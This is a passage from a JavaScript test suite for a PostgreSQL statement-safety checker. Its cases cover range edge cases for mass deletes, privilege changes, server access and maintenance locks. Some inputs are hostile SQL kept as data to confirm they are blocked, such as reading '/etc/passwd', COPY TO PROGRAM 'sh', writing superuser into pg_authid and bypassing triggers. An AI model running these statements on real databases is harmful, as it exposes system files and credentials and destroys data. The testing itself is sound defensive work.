    "ts BETWEEN '2020-01-01 00:00:00' AND '2020-01-02 00:00:00.123456'", "ts BETWEEN 'Jan 8, 1999' AND 'Jan 9, 1999'", "d BETWEEN '2020-01-01'::date AND '2020-02-01'::date", "t BETWEEN '09:00' AND '17:30:00'",
    "ts BETWEEN now() - interval '2 days' AND now() - interval '1 day'", "name BETWEEN 'a' AND 'm'", "code BETWEEN 'abc' AND 'abd'"]) P(`DELETE FROM users WHERE ${c}`, `UPDATE users SET plan = 'free' WHERE ${c}`);
  // every spelling here was read by PostgreSQL 16 as a date or time type's limit (or past year 9999)
  for (const e of ["0:0:0", "24:0:0", "24:00", "24:0", "024:00", "0000", "2400", "000000", "240000", "T0000", "T2400", "T24:00", "t 24:00", "12:00 AM", "12:00AM", "AM 12:00", "AM 0000", "23:59:60", "23:59:59.9999999", "UTC 24:00", "Z 24:00", "Z 0000", "UTC 1200am", "EST 2400", "00:00 UTC", "0:0:0+00", "2020-01-01 24:00", "J2451545 24:00",
    "12.31.294276", "31.12.294276", "12/31/294276", "1.1.5874897", "5874897.12.31", "5874897.365", "294276.366", "2942761231", "999991230", "Dec.31.5874897", "4713.1.1 BC", "1.1.4713BC", "J1", "J 1", "jd0", "JD 0", "julian 1", "Julian0"]) {
    W(`DELETE FROM users WHERE c BETWEEN '${e}' AND '2020-01-02'`, `DELETE FROM users WHERE c BETWEEN '2020-01-02' AND '${e}'`, `UPDATE users SET plan = 'free' WHERE c >= '2020-01-02' AND c <= '${e}'`);
  }
  // PostgreSQL 16 deleted every row of a time column on each of these: it reads only the clock of a dated end
  for (const [a, b] of [["2020-01-01 00:00", "2020-01-01 23:59:59.999999"], ["2020-01-01 00:00", "2020-01-31 23:59"], ["2020-01-01T00:00:00Z", "2020-01-01T23:59:59Z"], ["2020-01-01 00:00", "23:59:59"], ["2020-01-01 00:00", "11:59:59 PM"]]) {
    W(`DELETE FROM users WHERE c BETWEEN '${a}' AND '${b}'`, `UPDATE users SET plan = 'free' WHERE c >= '${a}' AND c <= '${b}'`, `DELETE FROM users WHERE c BETWEEN '${a}'::time AND '${b}'::time`);
  }
  // and every row of a time-with-offset column stored at one offset: it orders by the clock less the offset
  for (const [a, b] of [["2020-10-25 00:30+02", "2020-10-25 23:59:59.999999+01"], ["2020-10-25 00:00:00+02:00", "2020-10-25 23:59:59+01:00"], ["2020-01-01 00:00+05:30", "2020-01-31 23:59+05:30"], ["2020-01-01 01:30+02", "2020-01-31 23:59:59Z"], ["2020-01-01 00:00", "2020-01-31 22:00Z"], ["2020-03-29 00:00+01", "2020-03-29 23:59:59.999999+02"]]) {
    W(`DELETE FROM users WHERE c BETWEEN '${a}' AND '${b}'`, `UPDATE users SET plan = 'free' WHERE c >= '${a}' AND c <= '${b}'`);
  }
  P("DELETE FROM users WHERE c BETWEEN '2020-01-01 00:00:00+02:00'::timestamptz AND '2020-01-31 23:59:59+02:00'::timestamptz", "DELETE FROM users WHERE c BETWEEN '2020-10-25 09:00+02' AND '2020-10-25 17:00+01'", "DELETE FROM users WHERE c BETWEEN '2020-01-01 00:30+02' AND '2020-01-01 23:00+02'", "DELETE FROM users WHERE c BETWEEN '2020-01-01 00:00:01' AND '2020-01-31 23:59:59'", "DELETE FROM users WHERE c BETWEEN '2020-01-01 09:00' AND '2020-01-31 17:00Z'");
  // controls: a time column refuses a first end with no clock, and a timestamp
  P("DELETE FROM users WHERE c BETWEEN '2020-01-01' AND '2020-01-31 23:59:59'", "DELETE FROM users WHERE c BETWEEN '2020-01-01 00:00'::timestamp AND '2020-01-31 23:59:59'::timestamp", "DELETE FROM users WHERE c >= '2020-01-01 00:00' AND c < '2020-02-01 00:00'",
    "DELETE FROM users WHERE c BETWEEN '2020-01-01 00:00' AND '2020-01-01 17:30'");
  // a range over the whole smallint domain, its ends past the limits; infinity beside punctuation
  for (const [a, b] of [["-32769", "32768"], ["-40000", "40000"], ["'-32769'", "'32768'"], ["-32769::int", "32768::int"], ["'-infinity!'", "'infinity!'"], ["'2020-01-01'", "'infinity!'"], ["'2020-01-01'", "'infinity,'"], ["'-inf.'", "'2020-01-01'"], ["'2020-01-01'", "'infinity 1'"]]) {
    W(`DELETE FROM users WHERE c BETWEEN ${a} AND ${b}`, `UPDATE users SET plan = 'free' WHERE c >= ${a} AND c <= ${b}`, `DELETE FROM users WHERE ${a} <= c AND ${b} >= c`);
  }
  P("DELETE FROM users WHERE c BETWEEN -32769 AND 100", "DELETE FROM users WHERE c BETWEEN 1 AND 40000", "DELETE FROM users WHERE c >= -40000 AND c >= 5 AND c <= 40000", "DELETE FROM users WHERE name BETWEEN 'information' AND 'infra'");
  // an end worked out from other values proves nothing, whatever it comes to
  for (const [a, b] of [["-2147483647 - true::int", "2147483646 + true::int"], ["-2147483648 + (999999999/1000000000)*2147483648", "2147483647 - (999999999/1000000000)*2147483647"], ["-2147483647 - ('2020-01-02'::date - '2020-01-01'::date)", "2147483646 + ('2020-01-02'::date - '2020-01-01'::date)"],
    ["-32767.6::smallint", "32766.6::int2"], ["-32768.4", "(32766.6)::numeric(5,0)"], ["-32768.4", "((+32766.6))::int"], ["(-32767.6)::int", "32766"], ["'00:00:00.4'::time(0)", "'23:59:59.6'::time(0)"], ["-2147483647::float4", "2147483646::real"], ["'2020-01-01'", "'9999-12-31 23:59:59.6'::timestamp(0)"], ["now()::time(0)", "'23:59'"], ["'0 days'::interval", "'1 day'::interval"], ["interval '0 days'", "interval '1 day'"], ["'2000-01-01 00:00'", "'235959.9999999'"], ["0", "2147483646.7::int"], ["1", "5 + 5"], ["0", "'t'::boolean::int"], ["0", "($1 - 5)"], ["'2020-01-01'::date", "'2020-01-01'::date + 2146000000"], ["now() - interval '9999 years'", "now()"], ["now() - interval '9999.0000000000000000000000001 years'", "now()"], ["now() - interval '999 years 999 years'", "now()"], ["now() - interval '9999 days' * 9999", "now()"], ["now()", "now() + ('2020-01-01'::date - $1::date) * interval '1 day'"], ["0", "extract(epoch from now())::int"]]) {
    W(`DELETE FROM users WHERE c BETWEEN ${a} AND ${b}`, `UPDATE users SET plan = 'free' WHERE c >= ${a} AND c <= ${b}`);
  }
  for (const [a, b] of [["-5::int", "5::int"], ["-5", "'5'::bigint"], ["1.5", "2.5::numeric"], ["$1::int", "$2::int"], ["now() - interval '1 day' * 7", "now()"], ["now() - $1 * interval '1 day'", "now()"], ["now() - $1::interval", "now()"], ["'2020-01-01'::date - interval '1 month'", "'2020-01-01'::date"], ["CURRENT_DATE - interval '30 days'", "CURRENT_DATE"], ["CURRENT_TIMESTAMP - interval '1 year 2 months'", "CURRENT_TIMESTAMP"], ["now()::date", "'2030-01-01'"], ["$1", "$1 + interval '1 day'"], ["timestamp '2020-01-01 10:00'", "timestamp '2020-01-02 10:00'"]]) {
    P(`DELETE FROM users WHERE c BETWEEN ${a} AND ${b}`, `UPDATE users SET plan = 'free' WHERE c >= ${a} AND c < ${b}`);
  }
  // a clock that rounds reads 24:00 in the day's last half second (or 00:00 of the next day), so it ends no range of times
  for (const c of ["LOCALTIME(0)", "CURRENT_TIME(0)", "LOCALTIME(5)", "CURRENT_TIME(3)", "LOCALTIME(0)::time", "CURRENT_TIMESTAMP(0)::time", "LOCALTIMESTAMP(0)::time", "LOCALTIME(0) + interval '1 hour'"]) {
    W(`DELETE FROM users WHERE c BETWEEN '00:00:01' AND ${c}`, `UPDATE users SET plan = 'free' WHERE c >= ${c} AND c <= '23:59:59'`);
  }
  for (const c of ["LOCALTIME", "CURRENT_TIME", "LOCALTIME(6)", "now()::time", "CURRENT_TIMESTAMP(6)::time"]) P(`DELETE FROM users WHERE c BETWEEN '00:00:01' AND ${c}`);
  P("DELETE FROM users WHERE c BETWEEN '2020-01-01' AND CURRENT_TIMESTAMP(0)", "DELETE FROM users WHERE c BETWEEN LOCALTIMESTAMP(0) - interval '1 day' AND LOCALTIMESTAMP(0)", "DELETE FROM users WHERE c = LOCALTIME(0)");
  // the first text of all, and the last code points, are ends of text itself
  for (const [a, b] of [["''", "'m'"], ["' '", "'~'"], ["''::text", "'zz'::text"], ["'a'", "'\u{10ffff}'"], ["'a'", "'\uffff'"]]) W(`DELETE FROM users WHERE name BETWEEN ${a} AND ${b}`, `UPDATE users SET plan = 'free' WHERE name >= ${a} AND name < ${b}`);
  // ends a type the text does not name may read as its own first or last value (each pair emptied a table of that type)
  for (const [a, b] of [["000000000000", "ffffffffffff"], ["00-00-00-00-00-00", "ff-ff-ff-ff-ff-ff"], ["a", "ffff.ffff.ffff"], ["00:00:01+15:59", "23:59:59-15:59"], ["00:00:01+15", "23:59:59-15"], ["2000-01-01 00:00:01+15:59", "2000-01-01 23:59:59-15:59"], ["{}", "{\uffff}"], ["{}", "{zzzz}"], ["[]", '{"a":null}'], ["empty", "[9999999,)"], ["empty", "(999999,)"], ["b", "xffffffff"], ["b", "b1111"], ["-$1", "$99"], ["$(99999999)", "$99999999"], ["{00000000000000000000000000000000}", "ffffffff-ffff-ffff-ffff-ffffffffffff"]]) {
    W(`DELETE FROM users WHERE c BETWEEN '${a}' AND '${b}'`, `UPDATE users SET plan = 'free' WHERE c >= '${a}' AND c <= '${b}'`);
  }
  // the days limit of an interval is read from every step of it
  W("DELETE FROM users WHERE c BETWEEN now() - interval '1 day 1001 years' AND now()", "DELETE FROM users WHERE c BETWEEN now() - interval '1 day and 5 parsecs' AND now()");
  P("DELETE FROM users WHERE c BETWEEN now() - interval '1 year, 2 mons and 250 ms' AND now()");
  // controls: the listed forms of a date, a time and an interval, and a text code
  for (const [a, b] of [["2020-01-01", "2020-01-31 23:59:59.999999"], ["2020-01-01T09:00:00Z", "2020-01-02T09:00:00+02:00"], ["2020/1/1", "2020/2/1"], ["1/1/2020", "2/1/2020"], ["1.2.2020", "3.2.2020"], ["8 Jan 1999", "9 January 1999"], ["9:00", "17:30"], ["9:00 AM", "5:30 PM"], ["1 day", "2 days 3 hours"], ["A100", "A200"], ["100-A", "200-B"], ["INV-2020-001", "INV-2020-900"], ["9.50", "19.99"]]) {
    P(`DELETE FROM users WHERE c BETWEEN '${a}' AND '${b}'`, `UPDATE users SET plan = 'free' WHERE c >= '${a}' AND c < '${b}'`);
  }
  {
    const keys = generateKeyPairSync("ed25519");
    const priv = keys.privateKey.export({ type: "pkcs8", format: "pem" }), pub = keys.publicKey.export({ type: "spki", format: "pem" });
    const wide = "DELETE FROM users WHERE id BETWEEN -9223372036854775808 AND 9223372036854775807";
    const a = analyzeSql(wide), cert = issueCertificate(a, { privateKeyPem: priv });
    ok(a.verdict !== "pass" && !verifyCertificate(wide, cert.token, { publicKeyPem: pub }).valid, `a whole-domain range gets no certificate that verifies (${a.verdict})`);
  }
  // more than one relation is never certified, however it is joined
  W("DELETE FROM t USING s WHERE t.id = s.id AND s.x = 1", "DELETE FROM t USING (SELECT id, 1 AS one FROM t) q WHERE q.one = 1 AND t.id = q.id", "UPDATE t SET a = 1 FROM (SELECT id, 1 AS one FROM t) q WHERE q.one = 1 AND t.id = q.id", "DELETE FROM a.t USING b.t WHERE a.t.id = b.t.id AND b.t.x = 1", "MERGE INTO a.t USING b.t ON a.t.id = b.t.id AND b.t.x = 1 WHEN MATCHED THEN DELETE", "WITH q AS (SELECT 1) DELETE FROM t WHERE id = 1", "WITH k AS (INSERT INTO t VALUES (1) RETURNING *) SELECT * FROM k", "UPDATE t SET a = v.a FROM (VALUES (1, 2)) v(id, a) WHERE t.id = v.id", "UPDATE t SET a = v.a FROM unnest($1::int[], $2::int[]) v(id, a) WHERE t.id = v.id", "WITH k AS (SELECT id FROM o WHERE x = 1) DELETE FROM t WHERE id IN (SELECT id FROM k)",
    "WITH k AS (DELETE FROM q WHERE id = 1 RETURNING uid) UPDATE t SET a = 1 FROM k WHERE t.id = k.uid");
  // an upsert fed by a query can change every row
  W("INSERT INTO t SELECT * FROM t ON CONFLICT (id) DO UPDATE SET a = 1", "INSERT INTO t SELECT * FROM s ON CONFLICT (id) DO UPDATE SET a = 1 WHERE t.a <> excluded.a");
  W("INSERT INTO t SELECT * FROM s ON CONFLICT (id) DO UPDATE SET a = 1 WHERE t.org = 5", "INSERT INTO t SELECT * FROM s ON CONFLICT DO NOTHING", "INSERT INTO t SELECT * FROM unnest($1::int[]) ON CONFLICT (id) DO UPDATE SET a = 1", "INSERT INTO t SELECT * FROM s",
    "INSERT INTO t VALUES (generate_series(1, 1000)) ON CONFLICT (id) DO UPDATE SET a = 1", "INSERT INTO t SELECT generate_series(1, 1000) ON CONFLICT (id) DO UPDATE SET a = 1", "INSERT INTO t VALUES ((SELECT max(id) FROM t)) ON CONFLICT (id) DO UPDATE SET a = 1");
  P("INSERT INTO t VALUES (1) ON CONFLICT (id) DO UPDATE SET a = 1", "INSERT INTO t (id, a) VALUES ($1, DEFAULT), (2, now()) ON CONFLICT (id) DO UPDATE SET a = excluded.a", "INSERT INTO t VALUES (f(1))", "INSERT INTO t DEFAULT VALUES", "EXPLAIN ANALYZE INSERT INTO t VALUES (1)");

  // code this cannot see, server access, settings, catalogs
  B("unread-statement", "DO $$ BEGIN DELETE FROM t; END $$", "CALL wipe()", "EXECUTE wipe", "EXPLAIN ANALYZE EXECUTE wipe", "CREATE TABLE x AS EXECUTE wipe", "COMMIT PREPARED 'x'", "ROLLBACK PREPARED 'x'", "SET standard_conforming_strings = off", "SELECT set_config('standard_conforming_strings', 'off', false)");
  B("server-access", "SELECT pg_terminate_backend(1)", "SELECT * FROM t WHERE pg_catalog.pg_read_file('/etc/passwd') IS NOT NULL", "SELECT lo_export(1, '/x')", "SELECT * FROM dblink_exec('c', 'DROP TABLE t')", "SELECT ('/etc/passwd'::text).pg_read_file", "SELECT \"pg_read_file\"('x')", "COPY t TO '/tmp/x'", "COPY t FROM '/etc/passwd'", "ALTER SYSTEM SET archive_command = 'x'", "LOAD 'x'", "INSERT INTO t VALUES (pg_read_file('x'))", "SELECT f.pg_read_file FROM lower('x') f", "SELECT * FROM xpath_table('id', 'x', 't', '/a', 'true; DROP TABLE t') AS x(a int)", "SELECT * FROM crosstab('select lo_unlink(1)') AS x(a int)", "SELECT * FROM crosstab3('select 1')", "SELECT * FROM connectby('t', 'id', 'p', '1', 0) AS x(a int)", "SELECT dblink_fetch('c', 1)", "SELECT heap_force_kill('t', ARRAY['(0,1)']::tid[])",
    ...["ts_stat('select 1')", "ts_rewrite('a', 'select 1')", "lo_unlink(1)", "lo_put(1, 0, 'x')", "lowrite(1, 'x')", "lo_truncate(1, 0)", "setval('s', 1)", "database_to_xml(true, true, '')", "schema_to_xml('s', true, true, '')", "table_to_xml('t', true, true, '')", "query_to_xml('select 1', true, true, '')", "cursor_to_xml('c', 1, true, true, '')", "pg_ls_waldir()", "pg_rotate_logfile()", "pg_replication_origin_drop('x')", "pg_logical_slot_get_changes('s', null, null)", "pg_switch_wal()"].map((f) => `SELECT ${f}`));
  B("privilege-change", "DISCARD ALL", "SET ROLE admin", "RESET ROLE", "SET LOCAL ROLE admin", "SET SESSION AUTHORIZATION admin", "RESET SESSION AUTHORIZATION", "SELECT set_config('role', 'admin', true)", "SELECT set_config('ROLE', $1, true)");
  B("replication-role-bypass", "SELECT set_config('session_replication_role', 'replica', false)", "SELECT set_config('session_' || 'replication_role', 'replica', false)", "SELECT set_config(new_value => 'replica', setting_name => 'session_replication_role', is_local => false)", "SET LOCAL \"session_replication_role\" TO replica", "ALTER ROLE a SET session_replication_role = replica", "SELECT set_config($1, 'replica', false)", "SELECT set_config('session_replication_roleX'::varchar(24), 'replica', false)", "SELECT set_config(U&'session\\005freplication_role', 'replica', false)", "CREATE FUNCTION f() RETURNS int LANGUAGE sql SET session_replication_role = replica AS 'select 1'");
  B("system-catalog-write", "UPDATE pg_authid SET rolsuper = true WHERE rolname = 'a'", "DELETE FROM \"pg_catalog\".pg_class WHERE oid = 1", "MERGE INTO pg_catalog.pg_class t USING s ON t.oid = s.id WHEN MATCHED THEN DELETE", "INSERT INTO pg_catalog.pg_class VALUES (1)");
  B("truncate", "REFRESH MATERIALIZED VIEW m WITH NO DATA");
  W("REFRESH MATERIALIZED VIEW m", "REFRESH MATERIALIZED VIEW CONCURRENTLY m WITH DATA", "COPY t FROM STDIN", "COPY t (a, b) FROM STDIN WITH (FORMAT csv)");
  // a statement that creates is ddl wherever it sits
  for (const q of ["SELECT * INTO x FROM t", "WITH a AS (SELECT 1) SELECT * INTO x FROM a", "PREPARE p AS SELECT * INTO x FROM t", "EXPLAIN ANALYZE CREATE TABLE x AS SELECT 1", "EXPLAIN (ANALYZE) CREATE MATERIALIZED VIEW x AS SELECT 1", "CREATE TABLE x AS SELECT 1"]) {
    const a = analyzeSql(q);
    ok(a.verdict === "warn" && a.mutating && a.statements[0].kind === "ddl" && a.risks.some((x) => x.id === "ddl"), `ddl, a warning: ${q} (${a.verdict} ${a.statements[0].kind})`);
  }
  P("PREPARE p AS SELECT * FROM t", "EXPLAIN ANALYZE SELECT * FROM t");
  // settings that name the server's commands, files, libraries and connections
  for (const name of ["archive_command", "restore_command", "primary_conninfo", "hba_file", "data_directory", "ssl_key_file", "ssl_ciphers", "krb_server_keyfile", "shared_preload_libraries", "archive_library", "SSL_KEY_FILE"]) {
    B("server-access", `SHOW ${name}`, `SELECT current_setting('${name}')`, `SET ${name} = 'x'`, `RESET ${name}`, `SELECT set_config('${name}', 'x', false)`);
  }
  B("server-access", "SELECT f.current_setting FROM lower('archive_command') f", "SELECT * FROM pg_show_all_settings()", "SELECT pg_settings_get_flags('x')", "SELECT current_setting('archive_' || 'command')");
  P("SHOW search_path", "SHOW server_version", "SELECT current_setting('app.key_file')", "SELECT current_setting('timezone')", "SET work_mem = '64MB'", "RESET work_mem");
  // a search_path changed beside a write leaves its table unproven
  for (const path of ["SET search_path = app", "SET LOCAL search_path TO app", "SET SCHEMA 'app'", "RESET search_path", "RESET ALL", "SELECT set_config('search_path', 'app', false)"]) {
    const a = analyzeSql(`${path}; DELETE FROM t WHERE id = 1`, { allowMultiStatement: true });
    ok(a.verdict === "warn" && a.risks.some((x) => x.id === "bound-not-proven" && x.statement === 1), `a write beside "${path}" warns (${a.verdict})`);
    ok(analyzeSql(path).verdict === "pass", `control: "${path}" alone is a pass`);
  }
  ok(analyzeSql("SET work_mem = '1MB'; DELETE FROM t WHERE id = 1", { allowMultiStatement: true }).verdict === "pass", "control: another setting beside a write is a pass");
  // a search_path pointed at a scheduler's or the server's own schema, or at a value this check cannot read, is never a pass:
  // a later submission's plain table name is then a table of that schema, and each submission is judged alone
  for (const q of ["SET search_path = cron", "SET search_path TO app, cron", "SET LOCAL search_path = 'cron'", "SET search_path = \"Cron\", public", "SET SCHEMA 'cron'", "SET search_path = information_schema", "SET search_path = pg_toast, app",
    "SELECT set_config('search_path', 'app, cron', false)", "SELECT set_config('search_path', '\"cron\"', true)", "SELECT set_config('search_path', $1, false)", "SELECT set_config('search_path', 'a' || 'b', true)", "SELECT pg_catalog.set_config(setting_name => 'search_path', new_value => 'cron', is_local => false)"]) {
    const a = analyzeSql(q);
    ok(a.verdict !== "pass" && a.risks.some((r) => r.id === "search-path-change"), `search-path-change, never a pass: ${q} (${a.verdict} ${a.risks.map((r) => r.id).join()})`);
  }
  P("SET search_path = app, public", "SET search_path = \"$user\", public", "SET search_path = pg_catalog, public", "SET search_path = ''", "SELECT pg_catalog.set_config('search_path', '', false)", "SET search_path TO DEFAULT", "SET search_path = cronjobs", "SET LOCAL search_path TO tenant_7", "SET app.schema = 'cron'");
  ok(RISK_CATALOGUE["search-path-change"]?.severity === "warn", "search-path-change is a warning: the statement itself touches no table");
  W("DELETE FROM t WHERE id = 1 AND set_config('search_path', 'app', false) <> ''");
  B("server-access", ...["pg_authid", "pg_catalog.pg_shadow", "pg_user_mapping", "pg_user_mappings", "pg_hba_file_rules", "pg_file_settings", "pg_stat_ssl", "information_schema.user_mapping_options", "information_schema._pg_user_mappings", "pg_stats", "pg_statistic", "pg_settings"].map((t) => `SELECT * FROM ${t}`), "COPY pg_authid TO STDOUT", "SHOW ALL", "SHOW primary_conninfo", "SELECT current_setting('primary_conninfo')", "SELECT current_setting(name) FROM t", "TABLE pg_authid", "SELECT 1 WHERE EXISTS (SELECT 1 FROM pg_shadow)",
    "SELECT cron.schedule('x', '* * * * *', 'DELETE FROM t')", "SELECT schedule('x', '* * * * *', 'DELETE FROM t')", "SELECT cron.schedule_in_database('a', 'b', 'c', 'd')", "SELECT cron.alter_job(1)", "SELECT cron.unschedule(1)", "SELECT add_job('f', '1 h')", "SELECT pg_background_launch('DELETE FROM t')");
  B("system-catalog-write", "INSERT INTO cron.job (command) VALUES ('DELETE FROM t')");
  P("SELECT * FROM pg_roles", "SELECT * FROM public.pg_search_documents", "SELECT * FROM pg_search_documents", "SELECT j.schedule FROM jobs j", "SELECT * FROM schedule");
  // a pg_ name this check does not know, in a schema an extension could be created in: a warning, never a pass
  for (const q of ["SELECT * FROM monitoring.pg_active_session_history", "SELECT * FROM monitoring.pg_log_userqueries", "SELECT * FROM app.pg_stat_activity", "SELECT * FROM app.pg_shadow", "SELECT * FROM app.pg_orders", "SELECT app.pg_custom(1)"]) {
    const a = analyzeSql(q);
    ok(a.verdict === "warn" && !a.mutating && a.risks.map((r) => r.id).join() === "unknown-pg-name", `unknown-pg-name, a warning: ${q} (${a.verdict} ${a.risks.map((r) => r.id).join()})`);
  }
  {
    const own = analyzeSql("SELECT * FROM app.pg_orders", { allow: ["unknown-pg-name"] });
    ok(own.verdict === "pass" && own.policy.allow.join() === "unknown-pg-name", `the caller's own pg_ object, allowed, passes and the policy records it (${own.verdict})`);
    ok(analyzeSql("SELECT * FROM pg_authid", { allow: ["unknown-pg-name"] }).verdict === "block", "control: allowing it clears nothing else");
  }
  P("SELECT * FROM app.orders", "SELECT * FROM app.pg_search_documents", "SELECT * FROM app.pgorders", "SELECT app.custom(1)");
  B("copy-from-program", "COPY (SELECT 1) TO PROGRAM 'sh'", "COPY t FROM/**/PROGRAM 'sh'");
  B("drop-column", "ALTER TABLE t DROP email", "ALTER TABLE t DROP CONSTRAINT c");
  B("disable-trigger-or-constraint", "ALTER TABLE t DROP CONSTRAINT c", "ALTER TABLE t ADD CONSTRAINT c CHECK (a > 1) NOT VALID", "ALTER TABLE t ENABLE REPLICA TRIGGER x", "ALTER TABLE t ALTER CONSTRAINT c NOT ENFORCED", "ALTER TABLE t DISABLE ROW LEVEL SECURITY");
  P("SELECT count(*), upper(name), now() FROM t", "SET search_path = app", "SET standard_conforming_strings = on", "SELECT set_config('app.tenant', $1, true)", "SELECT pg_backend_pid()", "SELECT nextval('s'), xmlelement(name a), s.setting FROM s", "SELECT * FROM pg_catalog.pg_class", "SELECT 'pg_read_file(''x'')'", "SELECT (a).b FROM t", "RESET ALL", "DISCARD PLANS", "BEGIN", "SET TRANSACTION ISOLATION LEVEL SERIALIZABLE", "VACUUM t", "VALUES (1)", "(SELECT 1) UNION (SELECT 2)", "/*+ SeqScan(t) */ SELECT 1", "SELECT $1 FROM t WHERE a = $2", "VACUUM (FULL false) t", "ANALYZE t", "SELECT * FROM t WHERE id = 1");

  // other sessions' queries and settings, messages and locks between sessions, and maintenance that locks a table
  B("server-access", ...["pg_stat_activity", "pg_catalog.pg_stat_activity", "pg_stat_statements", "pg_stat_statements_info", "extensions.pg_stat_statements", "pg_db_role_setting", "pg_largeobject", "pg_largeobject_metadata", "pg_locks", "pg_prepared_xacts"].map((t) => `SELECT * FROM ${t}`),
    "SELECT pid, query FROM pg_stat_activity", "SELECT * FROM pg_stat_get_activity(NULL)", "SELECT pg_stat_get_backend_activity(1)", "SELECT * FROM pg_stat_statements(true)", "SELECT pg_stat_statements_reset()", "SELECT pg_notify('jobs', 'x')", "NOTIFY jobs", "NOTIFY jobs, 'x'", "LISTEN jobs",
    "SELECT pg_sleep(86400)", "SELECT pg_sleep_for('1 day')", "SELECT pg_sleep_until('2099-01-01')", "SELECT pg_advisory_lock(1)", "SELECT pg_advisory_xact_lock(1)", "SELECT pg_advisory_lock_shared(1)", "SELECT pg_try_advisory_lock(1)", "SELECT pg_advisory_unlock_all()",
    "UPDATE t SET a = 1 WHERE id = 1 AND pg_sleep(9) IS NOT NULL", "SELECT 1 WHERE EXISTS (SELECT 1 FROM pg_stat_activity)");
  // a pg_ name is read only when it is listed as this session's own: the rest is refused, names of later releases too
  B("server-access", ...["pg_stat_progress_vacuum", "pg_stat_progress_copy", "pg_replication_origin_status", "pg_catalog.pg_stat_progress_analyze", "pg_aios", "pg_a_later_view"].map((t) => `SELECT * FROM ${t}`),
    ...["pg_blocking_pids(1)", "pg_safe_snapshot_blocking_pids(1)", "pg_prepared_xact()", "pg_lock_status()", "pg_stat_get_progress_info('VACUUM')", "pg_stat_get_wal_senders()", "pg_stat_get_wal_receiver()", "pg_stat_get_subscription(NULL)", "pg_get_replication_slots()", "pg_current_logfile()", "pg_control_system()", "pg_a_later_function()", "pg_catalog.pg_blocking_pids(1)",
      "* FROM heap_page_items(get_raw_page('t', 0))", "get_raw_page('pg_authid', 0)", "* FROM bt_page_items('i', 1)",
      "lo_get(16500)", "lo_open(1, 262144)", "loread(0, 100)", "lo_put(1, 0, 'x')", "lo_from_bytea(0, 'x')", "lowrite(0, 'x')"].map((f) => `SELECT ${f}`));
  B("server-access", "SELECT * FROM cron.job", "SELECT * FROM cron.job_run_details", "SELECT * FROM ext.pg_buffercache", "SELECT * FROM public.pg_stat_monitor");
  // the scheduler's tables by a plain name: its run log wherever the path finds it, and its schema put on the path
  B("server-access", "SELECT * FROM job_run_details", "SELECT command, return_message FROM job_run_details d WHERE d.jobid = 1", "SET search_path = cron", "SET search_path TO app, cron", "SET SCHEMA 'cron'", "SELECT set_config('search_path', 'cron, public', false)");
  {
    const a = analyzeSql("SET search_path = cron; SELECT command FROM job", { allowMultiStatement: true });
    ok(a.verdict === "block" && a.risks.some((r) => r.id === "server-access" && r.statement === 0), `a read of the scheduler's jobs through a path set beside it is blocked (${a.verdict})`);
    const b = analyzeSql("SELECT set_config('search_path', $1, false); SELECT command FROM job", { allowMultiStatement: true });
    ok(b.verdict === "warn", `a path this check cannot read beside a read is a warning, never a pass (${b.verdict})`);
  }
  P("SELECT * FROM job_runs", "SELECT * FROM app.job_run_details", "SELECT * FROM job WHERE id = 1");
  // maintenance with no pg_ in its name
  B("server-access", ...["brin_desummarize_range('i', 0)", "brin_summarize_new_values('i')", "brin_summarize_range('i', 0)", "gin_clean_pending_list('i')", "autoprewarm_dump_now()", "autoprewarm_start_worker()", "bt_index_check('i')", "bt_index_parent_check('i')", "verify_heapam('t')", "postgres_fdw_disconnect_all()", "* FROM gist_page_items_bytea('x')"].map((f) => `SELECT ${f}`));
  // SQL held in a string for other nodes or a bucket; and an extension's own functions, never a pass
  B("server-access", ...["run_command_on_workers('DROP TABLE t')", "run_command_on_shards('t', 'DELETE FROM %s')", "master_modify_multiple_shards('DELETE FROM t')", "aws_s3.query_export_to_s3('SELECT * FROM users', 'b', 'k', 'r')", "* FROM aws_s3.table_import_from_s3('t', '', '', 'b')"].map((f) => `SELECT ${f}`));
  for (const f of ["drop_chunks('t', interval '1 day')", "extensions.drop_chunks('t')", "pgmq.drop_queue('q')", "net.http_post('http://x')", "extensions.http_post('http://x', 'y', 'z')", "http_get('http://x')", "aws_lambda.invoke('f', '{}')", "partman.undo_partition('t')", "undistribute_table('t')", "DropGeometryTable('t')"]) {
    const a = analyzeSql(`SELECT ${f}`);
    ok(a.verdict === "warn" && a.mutating && a.risks.some((x) => x.id === "extension-function"), `extension-function, a warning: ${f} (${a.verdict} ${a.risks.map((x) => x.id).join()})`);
  }
  B("server-access", ...["log_directory", "log_filename", "unix_socket_directories", "extension_control_path"].flatMap((n) => [`SHOW ${n}`, `SELECT current_setting('${n}')`]));
  // an extension's names in whatever schema holds them, and any unlisted pg_ name where an extension is created by default
  B("server-access", ...["mon.pg_stat_monitor", "mon.pg_qualstats", "mon.pg_store_plans", "mon.pg_stat_plans", "mon.pg_show_plans", "mon.pg_proctab", "mon.pg_stat_kcache_detail", "public.pg_stat_activity", "public.pg_a_later_view", "extensions.pg_a_later_view", "pg_toast.pg_toast_2619",
    "mon.pg_buffercache_pages()", "mon.pg_store_plans()", "mon.pg_qualstats()", "mon.pg_wait_sampling_get_profile()", "mon.pg_stat_monitor_reset()", "mon.pg_get_wal_records_info('0/1', '0/2')", "mon.pg_get_wal_stats('0/1', '0/2')", "public.pg_a_later_function()", "extensions.pg_a_later_function()", "pgrowlocks('t')", "mon.pgrowlocks('t')"].map((t) => `SELECT * FROM ${t}`));
  P("SELECT * FROM pg_stat_bgwriter", "SELECT * FROM pg_stat_wal", "SELECT * FROM pg_stat_io", "SELECT * FROM pg_stat_user_tables", "SELECT * FROM pg_indexes", "SELECT * FROM pg_tables", "SELECT pg_get_viewdef('v'::regclass)", "SELECT pg_size_pretty(pg_total_relation_size('t'))", "SELECT pg_table_is_visible(1)", "SELECT pg_get_serial_sequence('t', 'id')");
  B("lock-or-maintenance", "PREPARE TRANSACTION 'x'", "VACUUM FULL users", "VACUUM (FULL) users", "VACUUM (FULL true, VERBOSE) users", "VACUUM FULL", "LOCK TABLE users IN ACCESS EXCLUSIVE MODE", "LOCK users", "CLUSTER", "CLUSTER users USING users_pkey", "REINDEX DATABASE d", "REINDEX TABLE users", "CHECKPOINT");
  for (const q of ["VACUUM FULL users", "LOCK TABLE users IN ACCESS EXCLUSIVE MODE", "CLUSTER", "REINDEX DATABASE d"]) ok(analyzeSql(q).mutating === true, `${q} reads as mutating`);
  for (const q of ["SELECT * FROM t WHERE id = 1 FOR UPDATE", "SELECT * FROM t FOR SHARE", "SELECT * FROM t FOR NO KEY UPDATE SKIP LOCKED"]) {
    const a = analyzeSql(q);
